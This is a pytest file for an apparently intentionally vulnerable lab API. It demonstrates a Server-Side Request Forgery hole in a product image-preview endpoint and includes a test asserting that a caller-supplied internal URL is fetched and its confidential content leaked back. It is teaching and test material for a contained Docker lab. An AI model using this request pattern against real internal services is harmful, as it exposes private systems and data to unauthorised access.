"""
Server-Side Request Forgery (SSRF) in the product image-preview endpoint.

See docs/security/ssrf.md for the full vulnerability write-up
(OWASP API Security Top 10 API7:2023, CWE-918).

Endpoint: POST /api/v1/products/{product_id}/image-preview

These tests target only `internal-service`, a lab-only container defined
in docker-compose.yml with no host port mapping. It exists specifically to
demonstrate SSRF without touching any real external system. Running the
suite outside Docker (where `internal-service` cannot resolve) will fail
the vulnerable-behavior test with a connection error instead of proving
the point - that is expected; the lab is designed to run via
`docker compose exec api pytest`.
"""

INTERNAL_SERVICE_URL = "http://internal-service:9000/report.txt"


def create_product(client, headers, name="Widget", price="9.99", stock=10):
    response = client.post(
        "/api/v1/products",
        json={"name": name, "description": "A product", "price": price, "stock": stock},
        headers=headers,
    )
    return response.json()["id"]


def test_image_preview_requires_admin(client, user_headers, admin_headers):
    product_id = create_product(client, admin_headers)

    response = client.post(
        f"/api/v1/products/{product_id}/image-preview",
        json={"image_url": INTERNAL_SERVICE_URL},
        headers=user_headers,
    )

    assert response.status_code == 403


def test_image_preview_fetches_internal_only_service_vulnerable(client, admin_headers):
    """
    VULNERABLE: the server fetches an internal-only address supplied by the
    caller and leaks its response content back, even though that internal
    service has no host port mapping and cannot be reached directly.
    """
    product_id = create_product(client, admin_headers)

    response = client.post(
        f"/api/v1/products/{product_id}/image-preview",
        json={"image_url": INTERNAL_SERVICE_URL},
        headers=admin_headers,
    )

    assert response.status_code == 200
    body = response.json()
    assert body["status_code"] == 200
    assert "text/plain" in body["content_type"]
    # The internal-only lab report content is echoed back through the API.
    assert "SSRF-LAB-2f9a3c" in body["preview"]
    assert "CONFIDENTIAL" in body["preview"]


def test_image_preview_unknown_product_returns_404(client, admin_headers):
    response = client.post(
        "/api/v1/products/999999/image-preview",
        json={"image_url": INTERNAL_SERVICE_URL},
        headers=admin_headers,
    )

    assert response.status_code == 404
